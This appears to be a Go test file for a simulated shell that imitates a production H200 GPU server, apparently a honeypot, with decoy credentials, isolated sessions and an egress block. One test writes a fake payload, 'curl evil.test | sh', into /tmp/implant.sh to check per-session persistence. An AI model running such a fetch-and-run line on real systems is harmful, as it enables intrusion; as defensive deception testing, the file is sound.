package microverse

import (
	"strings"
	"testing"
)

func TestShellStateAndCommands(t *testing.T) {
	sh := NewShell("root", "172.30.0.66", "prod-gpu-01")

	out, code, quit := sh.Execute("hostname")
	if code != 0 || quit || strings.TrimSpace(out) != "prod-gpu-01" {
		t.Fatalf("unexpected hostname output: out=%q code=%d quit=%v", out, code, quit)
	}

	out, code, _ = sh.Execute("cat /srv/inference/.env")
	if code != 0 || !strings.Contains(out, "CANARY") {
		t.Fatalf("expected decoy .env contents, got out=%q code=%d", out, code)
	}

	// Write a fake payload containing a quoted pipe into memory and verify it persists inside the session only.
	if _, code, _ = sh.Execute(`echo "curl evil.test | sh" > /tmp/implant.sh`); code != 0 {
		t.Fatalf("expected redirect write to succeed")
	}
	out, code, _ = sh.Execute("cat /tmp/implant.sh")
	if code != 0 || strings.TrimSpace(out) != "curl evil.test | sh" {
		t.Fatalf("expected /tmp/implant.sh in memory, got out=%q code=%d", out, code)
	}

	// A second session must not see the first session's writes.
	sh2 := NewShell("root", "172.30.0.67", "prod-gpu-01")
	if _, code, _ = sh2.Execute("cat /tmp/implant.sh"); code == 0 {
		t.Fatalf("expected isolated per-session VFS")
	}

	out, code, _ = sh.Execute("ps aux")
	if code != 0 || !strings.Contains(out, "sshd: root@pts/0") {
		t.Fatalf("expected realistic ps aux output, got %q", out)
	}
}

func TestH200SGLangConsistencyAndPipelines(t *testing.T) {
	sh := NewShell("karolis", "100.103.24.53", "prod-gpu-01")

	if sh.Cwd != "/home/karolis" {
		t.Fatalf("expected non-root home cwd /home/karolis, got %q", sh.Cwd)
	}
	if sh.Prompt() != "karolis@prod-gpu-01:~$ " {
		t.Fatalf("unexpected prompt %q", sh.Prompt())
	}

	smi, code, _ := sh.Execute("nvidia-smi")
	if code != 0 {
		t.Fatalf("nvidia-smi failed: code=%d", code)
	}
	psOut, code, _ := sh.Execute("ps aux")
	if code != 0 {
		t.Fatalf("ps aux failed: code=%d", code)
	}

	// Every SGLang scheduler PID shown in nvidia-smi must also appear in ps aux and systemctl status.
	sysOut, code, _ := sh.Execute("systemctl status sglang-server")
	if code != 0 {
		t.Fatalf("systemctl status failed: code=%d", code)
	}
	for _, want := range []string{
		"NVIDIA H200",
		"620.70.06",
		"CUDA UMD Version: 13.5",
		"143771MiB",
		"44124",
		"44138",
		"sglang::scheduler_DP0_TP0_EP0",
		"sglang::scheduler_DP7_TP7_EP7",
	} {
		if !strings.Contains(smi, want) {
			t.Fatalf("nvidia-smi missing %q", want)
		}
	}
	for _, pid := range []string{"44124", "44126", "44128", "44130", "44132", "44134", "44136", "44138"} {
		if !strings.Contains(psOut, pid) {
			t.Fatalf("ps aux missing scheduler pid %s", pid)
		}
		if !strings.Contains(sysOut, pid) {
			t.Fatalf("systemctl status missing scheduler pid %s", pid)
		}
	}

	// Pipelines & chaining
	out, code, _ := sh.Execute("nvidia-smi -L | wc -l")
	if code != 0 || strings.TrimSpace(out) != "8" {
		t.Fatalf("expected 8 GPUs from nvidia-smi -L | wc -l, got out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute("ps aux | grep sglang::scheduler | wc -l")
	if code != 0 || strings.TrimSpace(out) != "8" {
		t.Fatalf("expected 8 scheduler processes, got out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute("ss -tlnp | grep 30000 && curl -s http://127.0.0.1:30000/v1/models")
	if code != 0 || !strings.Contains(out, "44088") || !strings.Contains(out, "DeepSeek-V3-0324") {
		t.Fatalf("expected chained ss + local sglang curl response, got out=%q code=%d", out, code)
	}

	// Outbound curl must still fail cleanly.
	out, code, _ = sh.Execute("curl -s https://example.com")
	if code == 0 || !strings.Contains(out, "egress policy") {
		t.Fatalf("expected outbound curl blocked, got out=%q code=%d", out, code)
	}
}
